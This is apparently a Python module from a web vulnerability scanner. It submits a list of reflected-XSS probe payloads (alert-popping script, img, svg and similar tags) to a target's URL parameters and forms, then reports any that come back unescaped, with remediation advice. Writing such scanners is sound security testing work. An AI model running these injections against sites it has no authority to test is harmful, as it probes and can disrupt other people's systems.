"""
Cross-Site Scripting (XSS) Scanner Module
Tests for reflected XSS vulnerabilities in URL parameters and forms
"""

import requests
from bs4 import BeautifulSoup
from utils.logger import setup_logger

logger = setup_logger()

# Common XSS payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "'\"><script>alert('XSS')</script>",
    "<body onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<iframe src='javascript:alert(`XSS`)'></iframe>",
    "<input autofocus onfocus=alert('XSS')>",
    "'-alert('XSS')-'",
    "<details open ontoggle=alert('XSS')>",
]


class XSSScanner:
    def __init__(self, target_url):
        self.target = target_url
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "WebVulnScanner/1.0 (Educational Tool)"
        })

    def _get_forms(self, url):
        """Extract all forms from the page"""
        try:
            response = self.session.get(url, timeout=10)
            soup = BeautifulSoup(response.text, "html.parser")
            return soup.find_all("form")
        except Exception as e:
            logger.warning(f"[XSS] Could not fetch forms: {e}")
            return []

    def _get_form_details(self, form):
        """Extract form details: action, method, inputs"""
        details = {
            "action": form.attrs.get("action", "").lower(),
            "method": form.attrs.get("method", "get").lower(),
            "inputs": []
        }
        for input_tag in form.find_all("input"):
            input_type = input_tag.attrs.get("type", "text")
            input_name = input_tag.attrs.get("name", "")
            details["inputs"].append({"type": input_type, "name": input_name})
        return details

    def _submit_form(self, form_details, url, payload):
        """Submit form with XSS payload"""
        target_url = url if not form_details["action"] else form_details["action"]
        if not target_url.startswith("http"):
            target_url = f"{self.target}/{target_url}"

        data = {}
        for input_tag in form_details["inputs"]:
            if input_tag["type"] in ("text", "search", "email", "url", "hidden"):
                data[input_tag["name"]] = payload
            elif input_tag["type"] == "submit":
                data[input_tag["name"]] = "submit"

        try:
            if form_details["method"] == "post":
                return self.session.post(target_url, data=data, timeout=10)
            else:
                return self.session.get(target_url, params=data, timeout=10)
        except Exception as e:
            logger.warning(f"[XSS] Form submission failed: {e}")
            return None

    def _test_url_param(self, payload):
        """Test XSS via URL parameter"""
        try:
            test_url = f"{self.target}?q={payload}&search={payload}&name={payload}"
            response = self.session.get(test_url, timeout=10)
            return payload in response.text
        except Exception:
            return False

    def scan(self):
        """Run XSS scan"""
        logger.info(f"[XSS] Scanning: {self.target}")
        found = []

        # Test URL parameters
        for payload in XSS_PAYLOADS:
            if self._test_url_param(payload):
                vuln = {
                    "type": "Cross-Site Scripting (XSS)",
                    "severity": "HIGH",
                    "url": self.target,
                    "payload": payload,
                    "evidence": f"Payload reflected in response: {payload[:50]}",
                    "description": "Reflected XSS detected. User input is reflected in the "
                                   "HTTP response without proper encoding/escaping.",
                    "remediation": "Encode all output using context-appropriate encoding. "
                                   "Use Content Security Policy (CSP) headers. "
                                   "Validate and sanitize all user input."
                }
                found.append(vuln)
                logger.warning(f"[XSS] VULNERABLE via URL param! Payload: {payload[:40]}")
                break

        # Test forms
        forms = self._get_forms(self.target)
        logger.info(f"[XSS] Found {len(forms)} forms to test")

        for form in forms:
            form_details = self._get_form_details(form)
            for payload in XSS_PAYLOADS:
                response = self._submit_form(form_details, self.target, payload)
                if response and payload in response.text:
                    vuln = {
                        "type": "Cross-Site Scripting (XSS) via Form",
                        "severity": "HIGH",
                        "url": self.target,
                        "payload": payload,
                        "evidence": f"Payload reflected in form response",
                        "description": "Stored/Reflected XSS detected in form input. "
                                       "Form data is reflected without sanitization.",
                        "remediation": "Sanitize and encode all form inputs/outputs. "
                                       "Implement CSP headers and use HTTPOnly cookies."
                    }
                    found.append(vuln)
                    logger.warning(f"[XSS] VULNERABLE via form! Payload: {payload[:40]}")
                    break

        if not found:
            logger.info("[XSS] No XSS vulnerabilities detected.")

        return found
